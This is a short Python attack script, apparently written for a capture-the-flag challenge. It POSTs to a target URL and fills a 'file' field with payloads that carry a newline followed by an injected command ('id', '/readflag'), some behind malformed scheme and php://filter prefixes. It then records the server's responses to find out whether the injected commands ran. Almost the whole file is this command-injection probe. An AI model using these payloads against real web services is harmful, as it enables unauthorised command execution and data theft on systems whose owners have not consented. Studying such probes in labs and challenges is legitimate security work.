#!/usr/bin/env python3
from __future__ import annotations

import json
import re
import sys
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
URL = sys.argv[1] if len(sys.argv) > 1 else (ROOT / "target_url.txt").read_text().strip()
OUT = ROOT / "warning_command_surface.out"


def hit(path: str) -> str:
    data = urllib.parse.urlencode({"submit": "{}", "key": "x", "file": path}).encode()
    req = urllib.request.Request(URL, data=data, method="POST")
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.read().decode("utf-8", "replace")


def main() -> None:
    payloads = [
        "/no/such/file",
        "/no/such/file\nid\n",
        "/no/such/file\n/readflag\n",
        "bad://host/path\n/readflag\n",
        "php://filter/nope/resource=/nope\n/readflag\n",
    ]
    lines = [json.dumps({"url": URL}, sort_keys=True)]
    for p in payloads:
        text = hit(p)
        lines.append(json.dumps({
            "path_repr": repr(p),
            "len": len(text),
            "raw_newline_count": text.count("\n"),
            "contains_readflag_literal": "/readflag" in text,
            "prefix": text[:700],
        }, sort_keys=True))
    OUT.write_text("\n".join(lines) + "\n")
    print(OUT)


if __name__ == "__main__":
    main()
